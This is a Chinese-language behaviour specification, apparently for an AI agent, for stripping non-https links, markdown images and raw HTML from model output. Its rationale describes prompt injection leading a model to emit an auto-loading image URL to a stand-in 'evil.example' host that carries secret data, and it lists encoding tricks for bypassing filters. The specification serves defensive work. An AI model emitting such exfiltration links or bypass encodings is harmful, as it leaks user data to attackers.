---
id: output-unsafe-links
tests: [TestStripUnsafeLinks, TestStripUnsafeLinksBypass, TestStripUnsafeLinksPaddedTarget, TestStripUnsafeLinksRawHTML, TestStripUnsafeLinksContainerDef, TestStripUnsafeLinksBareAfterCut, TestStripUnsafeLinksCutWindow, TestRunTurn, TestTurnIntermediateMessageStripsLinks, TestTurnStripsLinksAcrossTextParts, FuzzStripUnsafeLinks]
behaviors: [output-unsafe-links]
---
# 送出的每則訊息只放行 https 連結，markdown 圖片一律拿掉

## 義務

- 模型回的每則訊息，在進對話紀錄與送出 `message` 事件之前，每個 text part 都過一次連結清理。包含：
  - 最終回答。
  - 帶工具呼叫的中間訊息。
  - `StopReason` 為 `error` 或 `aborted` 的半截回答。
  - 驗證器改寫後的最終回答。清理放在驗證器之後，驗證器加進去的連結也會被拿掉。
- 只有 `https://` 開頭的連結原樣保留，大小寫不拘（`HTTPS://` 也放行）。判斷 markdown 網址前，先照 CommonMark 解開反斜線跳脫與 HTML entity：`http\://`、`http&#58;//`、`javascript\:`、`&#106;avascript:` 都算原本的協定。
- markdown 連結 `[文字](URL "標題")` 的 URL 不是 `https://` 時，換成 `文字 [連結已移除]`，保留文字。涵蓋 CommonMark 的各種寫法：三種標題（`"…"`、`'…'`、`(…)`）、`<…>` 網址（可含空白）、成對的巢狀括號、網址前後與換行的空白、文字裡跳脫的方括號與成對的方括號、跨行的文字。
- 沒包成 markdown 的裸連結，協定不是 `https` 時，換成 `[連結已移除]`。涵蓋 `scheme://` 形式，以及 `javascript:`、`data:`、`vbscript:`、`file:`、`mailto:`、`http:`（關鍵字後面要接非空白字元）。
- autolink：`<協定:…>` 協定不是 `https` 時、`<email>`（畫面會變成 `mailto:`）一律換成 `[連結已移除]`。
- markdown 圖片一律拿掉，包含 `https`，換成 `文字 [圖片已移除]`。涵蓋 `![文字](URL)` 的所有行內寫法（同上面連結的各種寫法）、參考式 `![文字][參考]`、`![文字][]`、`![文字]`，以及連結文字裡的圖片（`[![x](…)](https://…)` 外層 https 連結保留、圖片拿掉）。`!` 被跳脫時也當圖片。圖片後面的括號解析不了時，照樣拿掉 `![文字]`。
- HTML 的 `<img` 與 `<image`（不分大小寫，HTML 解析器把 `<image>` 當 `<img>`）從 `<` 到第一個 `>` 換成 `[圖片已移除]`；沒有 `>` 時只換標籤名。
- 其他原始 HTML 一律不渲染：最後把每個標籤、註解、宣告、處理指令開頭的 `<`（後面接 ASCII 字母、`/`、`!`、`?`）換成 `&lt;`，畫面當文字顯示。會自動載入的寫法很多（`<video poster>`、`<source srcset>`、`<object data>`、`<iframe src>`、`<link href>`、`<svg><use href>`、`background=`、`style` 裡的 `url()` …），列黑名單列不完，所以不分標籤。留下的 `<https://…>`（autolink，或 `[x](<https://… 可以有空白>)`、`[r]: <https://…>` 這類角括號連結目的地，到第一個 `>` 為止、不含 `<` 與換行；`<https:` 開頭的一定不是 HTML 標籤）與一般的 `<`（`a < b`、`<-chan`、`< img`、`<中文>`）不動。
- 補洞：上面整理完的結果，在下面三種地方插一個空白，不論前面的步驟是否認得那段寫法（例如方括號被 code span 擋住而配錯、移除標記跟後文拼出新語法）：
  - 每個 `![` 變成 `! [`。結果一定不含 `![`，也就沒有 markdown 圖片。
  - `](` 後面的網址危險，或後面是解析得出來的 `(網址 "標題")`、網址不是 `https://` 時，變成 `] (`。
  - 參考式定義 `[標籤]:` 網址危險時變成 `[標籤] :`，不限行首（腳註 `[^1]:`、定義清單 `: `、task list `- [ ]` 裡的定義也會生效），不再是定義，用到它的參考式連結也就失效。定義的網址可以在下一行（含引用區塊的 `>` 續行）。https 與相對路徑的定義保留；參考式連結本身不改，它指向的定義已經處理過。
  - 「網址危險」：跳過空白、`>` 與一個 `<`，解開跳脫與 entity，照瀏覽器的做法去掉開頭的控制字元、刪掉 tab 與換行之後，不是 `https://` 開頭，而且是 `//`（含反斜線的變形）開頭，或有協定（`字母[字母數字+.-]*:`）。網址開頭（跳過空白、`>`、`<` 之後）到訊息結尾超過 512 bytes 又不是 `https://` 開頭，一律算危險：開頭塞滿會被去掉的填充字元（entity 寫的空白、控制字元、tab）時，前 512 bytes 看不到協定；512 bytes 的邊界切在 entity（`&#x3a;`）或反斜線跳脫（`\:`）中間時也判斷不準。量的是網址加上後面的整段文字，不只網址本身。相對路徑與一般文字不算危險，不插空白。
- 補洞只插空白，不會拼出新的 `![`、`](`、`]:`；插的空白緊接在 `]` 或 `!` 後面，改不了任何網址開頭的協定判斷。所以結果一定沒有 `![`，也沒有網址危險的 `](` 與定義。「解析得出來、不是 `https://`」那條是盡量：插了空白可能讓前面一組括號變得解析得出來，留下指向相對路徑的連結（相對路徑不是協定，不會執行程式或帶到別的網域）。補洞插的空白可能切開 `https://` 裸連結的尾巴，露出後面的非 https 網址（例如 `https://ok.example](http://evil.example)` 的 `(` 後面），所以清裸連結時，`https://` 網址只算到第一個可能補洞的位置（`![`、`](`、`]:`；落在成對括號中間時算到括號前面），後面的網址另外檢查。補洞放在清裸連結之後（移除標記接 `(` 可能拼出新的 `](`）。整段再清理一次仍不保證不變。處理時間與輸入長度成線性。
- 一般文字如 `13:30`、`asOf:10-20` 不受影響。
- 只處理 text part。清理不會改動呼叫端傳入的訊息內容切片。各 part 清理後，把全部 text part 直接串起來的文字（畫面與紀錄常這樣顯示）再清一次會變的話（例如 `!` 與 `[x]` 分在兩個 part、中間夾工具呼叫，串起來拼回圖片），全部文字併進第一個 text part、放清理後的整段，其他 text part 拿掉，工具呼叫等其他 part 照原順序留著。
- `text_delta` 串流事件在輸出檢查之前就送出，不經過清理。畫面要以最後 `Final: true` 的 `message` 事件內容取代串流文字。
- 寧可多拿：code span、程式碼區塊裡的同樣寫法也會被改（例如 Rust 的 `vec![1, 2]` 會被當成圖片拿掉、`handlers[name](arg)` 會被當成連結拿掉），其中 HTML 標籤的 `<` 會顯示成字面的 `&lt;`（例如程式碼裡的 `List<String>`）；相對路徑的 `](` 或定義後面還有超過 512 bytes 的文字時也會被斷開（例如 `[r]: ./guide` 後面接一段長說明）；`[a](&#104;ttps://…)` 這種 entity 寫的 https 會被裸連結那一步當成 `ttps://` 拿掉。
- 不做：不檢查 https 網址指向哪個網域；不檢查 thinking 與 toolCall 參數裡的連結；不處理 GFM 的 `www.` 自動連結、裸 email，以及 cmark-gfm 的 `xmpp:` 自動連結。

## 原因

畫面如果自動載入圖片，圖片網址本身就能把資料帶出去：模型被注入後輸出 `![x](https://evil.example/?d=機密)`，使用者什麼都沒點，資料已經送走（OWASP LLM02）。所以圖片不論協定一律拿掉。

markdown 的圖片與連結寫法很多（標題、巢狀括號、參考式、跳脫、entity），只認一種寫法的比對會被其他寫法繞過。所以先依 CommonMark 整理出好讀的結果，再用只插空白的補洞保證結果裡沒有 `![`、沒有指向其他協定的 `](` 與定義：補洞不看前面認不認得，也不會拼出新語法。`javascript:`、`data:` 這類協定則會在點擊時執行程式或載入內容，只留 https。

每則訊息都要過，是因為中間訊息與出錯的半截回答照樣會被畫面顯示，也會進對話紀錄，之後每一輪都會再送給模型。只清最終回答會留下漏洞。清理放在驗證器之後，是因為驗證器可能貼進複核回覆，那裡面也可能帶連結。
